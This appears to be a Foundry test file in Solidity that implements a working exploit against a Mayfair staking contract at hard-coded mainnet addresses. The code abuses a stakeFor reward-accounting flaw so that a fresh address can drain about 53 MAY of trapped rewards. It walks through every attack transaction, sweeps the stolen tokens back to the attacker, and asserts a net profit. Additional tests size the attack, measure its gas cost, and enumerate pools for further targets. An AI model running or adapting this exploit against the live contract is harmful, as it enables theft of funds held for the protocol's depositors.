// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function label(address, string calldata) external;
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMayfairStaking {
    function stake(uint256 pid, uint256 amount, address stakeFor, address delegatee) external;
    function exit(uint256 pid) external;
    function getReward(uint256 pid) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function rewardPerToken(uint256 pid) external view returns (uint256);
    function earned(uint256 pid, address account) external view returns (uint256);
    function balanceOf(uint256 pid, address account) external view returns (uint256);
    function depositedAmount(uint256 pid) external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
    function mayfair() external view returns (address);
}

contract MayfairStakeForExploitTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MAY = 0xF9DF075716B2D9B95616341DC6bC64c85e56645c;
    address constant OLD_STAKING = 0x5F54638dade598B9c478EcaB330C3E62861d00C1;
    address constant MAY_HOLDER = 0xa9A22eF391E6E9B3eFb4D9210e13F327662a23c4;

    address constant ATTACKER = address(0x00000000000000000000000000000000000A11cE);
    address constant FRESH = address(0x000000000000000000000000000000000000b0b0);

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    /// @notice EXTRACTABLE: the old Mayfair Staking implementation's stake() takes
    /// stakeFor and updates the reward modifier only for msg.sender.  A fresh
    /// stakeFor address therefore keeps rewardPerTokenPaid == 0 while its amount
    /// earns at the whole historical rewardPerTokenStored (0.3832e18) immediately.
    /// At block 537340000 the 0x5f54... staking contract still holds 53.281454 MAY
    /// of reward balance (and 319,338 MAY of ledger deposits but only that 53.28 MAY
    /// on-chain).  staking 138 MAY for a fresh address and calling exit() returns the
    /// 138 MAY principal and pays ~52.88 MAY of trapped reward to the fresh address.
    function testExploit_StakeForRewardTheft() public {
        emit log_named_uint("pinned block", block.number);
        emit log_named_uint("pinned timestamp", block.timestamp);
        emit log_named_uint("old staking MAY balance before", IERC20(MAY).balanceOf(OLD_STAKING));
        emit log_named_uint("old staking depositedAmount", IMayfairStaking(OLD_STAKING).depositedAmount(0));
        emit log_named_uint("old staking rewardPerToken", IMayfairStaking(OLD_STAKING).rewardPerToken(0));
        emit log_named_uint("old staking paused", IMayfairStaking(OLD_STAKING).paused() ? 1 : 0);
        emit log_named_address("old staking owner", IMayfairStaking(OLD_STAKING).owner());
        emit log_named_address("old staking mayfair", IMayfairStaking(OLD_STAKING).mayfair());
        require(!IMayfairStaking(OLD_STAKING).paused(), "paused");

        uint256 rewardPool = IERC20(MAY).balanceOf(OLD_STAKING);
        uint256 rpt = IMayfairStaking(OLD_STAKING).rewardPerToken(0);
        require(rewardPool > 0 && rpt > 0, "no reward balance/rate");
        // Maximum stake amount so fresh address's bogus reward claim <= reward pool.
        uint256 stakeAmt = (rewardPool * 1e18) / rpt;
        emit log_named_uint("stakeAmt (MAY wei)", stakeAmt);

        // Give attacker enough MAY from the original holder (13,761 MAY at pin).
        vm.prank(MAY_HOLDER);
        IERC20(MAY).transfer(ATTACKER, 200e18);
        uint256 attackerStart = IERC20(MAY).balanceOf(ATTACKER);
        require(attackerStart >= stakeAmt, "insufficient MAY");

        // Transaction 1: approve staking contract.
        vm.prank(ATTACKER);
        IERC20(MAY).approve(OLD_STAKING, type(uint256).max);

        // Transaction 2: attacker calls stake() with stakeFor = fresh attacker address.
        vm.prank(ATTACKER);
        IMayfairStaking(OLD_STAKING).stake(0, stakeAmt, FRESH, address(0));
        emit log_named_uint("fresh balanceOf after stake", IMayfairStaking(OLD_STAKING).balanceOf(0, FRESH));
        emit log_named_uint("fresh earned after stake", IMayfairStaking(OLD_STAKING).earned(0, FRESH));
        emit log_named_uint("old staking MAY balance after stake", IERC20(MAY).balanceOf(OLD_STAKING));
        require(IMayfairStaking(OLD_STAKING).earned(0, FRESH) > 0, "no inflated entitlement");

        // Transaction 3: fresh address calls exit(): withdraw principal then claim reward.
        vm.prank(FRESH);
        IMayfairStaking(OLD_STAKING).exit(0);
        uint256 freshMay = IERC20(MAY).balanceOf(FRESH);
        emit log_named_uint("fresh MAY after exit", freshMay);
        emit log_named_uint("old staking MAY balance after exit", IERC20(MAY).balanceOf(OLD_STAKING));

        // Sweep fresh balance back to attacker and measure net profit.
        vm.prank(FRESH);
        IERC20(MAY).transfer(ATTACKER, freshMay);
        uint256 attackerEnd = IERC20(MAY).balanceOf(ATTACKER);
        emit log_named_uint("attacker MAY start", attackerStart);
        emit log_named_uint("attacker MAY end", attackerEnd);
        emit log_named_uint("net profit MAY wei", attackerEnd - attackerStart);
        emit log_named_uint("net profit MAY", (attackerEnd - attackerStart) / 1e18);
        require(attackerEnd > attackerStart, "no net profit");
    }
}

contract MayfairExtraTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MAY = 0xF9DF075716B2D9B95616341DC6bC64c85e56645c;
    address constant OLD = 0x5F54638dade598B9c478EcaB330C3E62861d00C1;
    address constant HOLDER = 0xa9A22eF391E6E9B3eFb4D9210e13F327662a23c4;
    address constant ATTACKER = address(0x00000000000000000000000000000000000A11cE);
    address constant FRESH = address(0x000000000000000000000000000000000000b0b0);
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    receive() external payable {}
    function testPartialStakeOneMay() public {
        uint256 pool = IERC20(MAY).balanceOf(OLD);
        uint256 rpt = IMayfairStaking(OLD).rewardPerToken(0);
        emit log_named_uint("pool", pool);
        emit log_named_uint("rpt", rpt);
        vm.prank(HOLDER); IERC20(MAY).transfer(ATTACKER, 1e18);
        vm.startPrank(ATTACKER);
        IERC20(MAY).approve(OLD, type(uint256).max);
        IMayfairStaking(OLD).stake(0, 1e18, FRESH, address(0));
        vm.stopPrank();
        emit log_named_uint("freshEarnedFor1May", IMayfairStaking(OLD).earned(0, FRESH));
        vm.prank(FRESH); IMayfairStaking(OLD).exit(0);
        emit log_named_uint("freshMayAfter", IERC20(MAY).balanceOf(FRESH));
        emit log_named_uint("oldPoolAfter", IERC20(MAY).balanceOf(OLD));
    }
    function testGasAndZeroStakeNegative() public {
        uint256 g;
        uint256 pool = IERC20(MAY).balanceOf(OLD);
        uint256 rpt = IMayfairStaking(OLD).rewardPerToken(0);
        uint256 stakeAmt = (pool * 1e18) / rpt;
        vm.prank(HOLDER); IERC20(MAY).transfer(ATTACKER, 200e18);
        vm.startPrank(ATTACKER);
        IERC20(MAY).approve(OLD, type(uint256).max);
        g = gasleft(); IMayfairStaking(OLD).stake(0, stakeAmt, FRESH, address(0)); emit log_named_uint("gasStake", g - gasleft());
        vm.stopPrank();
        g = gasleft(); vm.prank(FRESH); IMayfairStaking(OLD).exit(0); emit log_named_uint("gasExit", g - gasleft());
        emit log_named_uint("oldPoolAfter", IERC20(MAY).balanceOf(OLD));
    }
    function testPoolInfoAll() public {
        // query poolInfo tuple via staticcall
        for (uint256 pid = 0; pid < 8; pid++) {
            (bool ok, bytes memory data) = OLD.staticcall(abi.encodeWithSignature("poolInfo(uint256)", pid));
            if (!ok) { emit log_named_uint("poolInfoEnd", pid); break; }
            (address stakingToken, uint256 depositedAmount, uint256 lastUpdateTime, uint256 rewardPerTokenStored, uint256 rewardsDuration, uint256 rewardRate, uint256 periodFinish, uint256 a, uint256 b, uint256 c, uint256 d) =
                abi.decode(data, (address,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256));
            emit log_named_uint("pid", pid);
            emit log_named_address("stakingToken", stakingToken);
            emit log_named_uint("depositedAmount", depositedAmount);
            emit log_named_uint("rewardRate", rewardRate);
            emit log_named_uint("periodFinish", periodFinish);
        }
    }
}
